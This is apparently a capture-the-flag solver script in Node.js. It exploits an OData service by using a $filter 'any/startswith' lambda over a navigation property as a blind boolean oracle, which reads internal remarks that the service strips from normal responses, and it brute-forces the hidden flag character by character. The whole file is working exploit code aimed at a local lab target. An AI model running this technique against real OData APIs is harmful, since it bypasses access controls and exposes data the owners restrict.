#!/usr/bin/env node
'use strict';

// Solver for "Avis de mauvais temps" — blind OData $filter lambda extraction.
//
// Usage:  node solve.js [base-url]
// Default base URL: http://localhost:8080
//
// Strategy
// --------
//  - $metadata declares an Activity entity with a navigation property
//    `RelatedRemarks` to a Remark entity.  /odata/Remarks is 403.
//  - $expand=RelatedRemarks looks tame: each activity returns at most a
//    single public-facing remark.  No flag.
//  - The post-query interceptor strips internal remarks at projection time.
//    But $filter lambdas evaluate upstream of that interceptor, so
//      $filter=RelatedRemarks/any(r: startswith(r/content, '<prefix>'))
//    is a boolean oracle over EVERY remark, internal or not.
//  - Walk the prefix one character at a time.  When `startswith(...,'DCI{')`
//    returns an activity, we know an internal remark exists with that prefix.
//    Extend until we close the flag with `}`.

const http = require('http');
const https = require('https');
const { URL } = require('url');

const BASE = (process.argv[2] || 'http://localhost:8080').replace(/\/+$/, '');
const ALPHABET = (
  'abcdefghijklmnopqrstuvwxyz' +
  'ABCDEFGHIJKLMNOPQRSTUVWXYZ' +
  '0123456789' +
  '_-{}+'
).split('');

// Encode only the characters that aren't safe inside an OData query string.
// We deliberately keep /, (, ), :, ,, ' literal so the OData parser sees the
// syntax it expects.
function odataEncode(s) {
  return s.replace(/[^A-Za-z0-9_\-./()',:!~*]/g, (c) =>
    '%' + c.charCodeAt(0).toString(16).toUpperCase().padStart(2, '0')
  );
}

function buildUrl(prefix) {
  // Single-quotes inside the OData filter must be doubled per the v4 spec.
  const escaped = prefix.replace(/'/g, "''");
  const filter = `RelatedRemarks/any(r: startswith(r/content, '${escaped}'))`;
  const qs = `$filter=${odataEncode(filter)}&$select=id&$top=1`;
  return `${BASE}/odata/Activities?${qs}`;
}

function get(url) {
  return new Promise((resolve, reject) => {
    const u = new URL(url);
    const lib = u.protocol === 'https:' ? https : http;
    lib
      .get(
        {
          hostname: u.hostname,
          port: u.port || (u.protocol === 'https:' ? 443 : 80),
          path: u.pathname + u.search,
          headers: { Accept: 'application/json' },
        },
        (res) => {
          let body = '';
          res.on('data', (c) => (body += c));
          res.on('end', () => {
            if (res.statusCode !== 200) {
              return reject(new Error(`HTTP ${res.statusCode}: ${body.slice(0, 200)}`));
            }
            try {
              resolve(JSON.parse(body));
            } catch (e) {
              reject(e);
            }
          });
        }
      )
      .on('error', reject);
  });
}

async function probe(prefix) {
  const r = await get(buildUrl(prefix));
  return Array.isArray(r.value) && r.value.length > 0;
}

(async () => {
  // Sanity: confirm the oracle responds to a known-good prefix.
  if (!(await probe('DCI{'))) {
    console.error('Oracle did not fire for DCI{ — wrong target or fix applied.');
    process.exit(2);
  }

  let flag = 'DCI{';
  process.stdout.write(flag);
  while (!flag.endsWith('}')) {
    let next = null;
    for (const c of ALPHABET) {
      if (await probe(flag + c)) {
        next = c;
        break;
      }
    }
    if (!next) {
      console.error('\nStuck after: ' + flag);
      process.exit(3);
    }
    flag += next;
    process.stdout.write(next);
    if (flag.length > 120) {
      console.error('\nFlag too long, aborting.');
      process.exit(4);
    }
  }
  process.stdout.write('\n');
  console.log('Extracted:', flag);
})().catch((e) => {
  console.error(e);
  process.exit(1);
});
